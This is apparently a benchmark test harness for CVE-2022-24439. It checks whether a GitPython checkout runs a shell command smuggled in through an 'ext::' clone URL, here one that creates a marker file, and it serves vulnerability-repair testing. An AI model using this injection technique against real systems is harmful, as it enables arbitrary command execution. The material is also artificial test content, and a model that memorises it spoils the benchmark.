#!/usr/bin/env python3
"""
PoC harness for CVE-2022-24439 (GitPython < 3.1.30, CWE-78 OS Command Injection).

GitPython's Repo.clone_from() passes the URL directly to git without validation.
The git ext:: pseudo-protocol tells git to execute an arbitrary shell command as
the transport helper, enabling OS command injection.

Attack: Repo.clone_from("ext::touch /tmp/marker", "/tmp/clone")
  → git clone "ext::touch /tmp/marker" /tmp/clone
  → git sees ext:: prefix, runs: touch /tmp/marker  (command injection!)
  → git clone fails (touch doesn't speak git protocol), but side effect occurred.

Fixed in 3.1.30: clone_from() validates URL and rejects ext:: protocol.
"""
import json
import os
import shutil
import sys
import tempfile

MARKER = "/tmp/gitpython_cve22439_pwned"


def _emit(harness_ok: bool, outcome: str, detail: str = "") -> None:
    payload: dict = {"schema_version": "1.0", "harness_ok": harness_ok, "outcome": outcome}
    if detail:
        payload["detail"] = detail
    print(json.dumps(payload))
    sys.stdout.flush()


def main() -> int:
    repo_path = os.path.realpath(
        os.environ.get("VULNREPAIR_REPO_PATH", os.getcwd())
    )
    # Remove repo root from sys.path so installed gitpython is not shadowed,
    # then insert repo root at front to use the patched/unpatched repo source.
    sys.path = [p for p in sys.path if p and os.path.realpath(p) != repo_path]
    sys.path.insert(0, repo_path)

    # Flush any cached imports
    for mod in list(sys.modules):
        if mod == "git" or mod.startswith("git."):
            del sys.modules[mod]

    try:
        import git  # noqa: PLC0415
    except ImportError as exc:
        _emit(False, "error", f"Could not import git: {exc}")
        return 1

    # Remove marker from previous runs
    if os.path.exists(MARKER):
        os.remove(MARKER)

    clone_dir = tempfile.mkdtemp(prefix="gitpython_poc_clone_")
    try:
        try:
            # The malicious URL: ext:: tells git to run "touch <MARKER>" as the
            # transport helper.  The clone will fail (touch doesn't speak the git
            # protocol) but the command injection side-effect has already occurred.
            git.Repo.clone_from(f"ext::touch {MARKER}", clone_dir)
        except Exception:
            # Expected: clone fails because touch doesn't speak git protocol.
            # The important question is whether the marker file was created first.
            pass
    finally:
        shutil.rmtree(clone_dir, ignore_errors=True)

    if os.path.exists(MARKER):
        _emit(
            True,
            "vulnerable",
            "OS command injection succeeded: marker file created via ext:: protocol",
        )
    else:
        _emit(
            True,
            "blocked",
            "ext:: URL rejected before git was invoked: marker file not created",
        )

    return 0


if __name__ == "__main__":
    sys.exit(main())
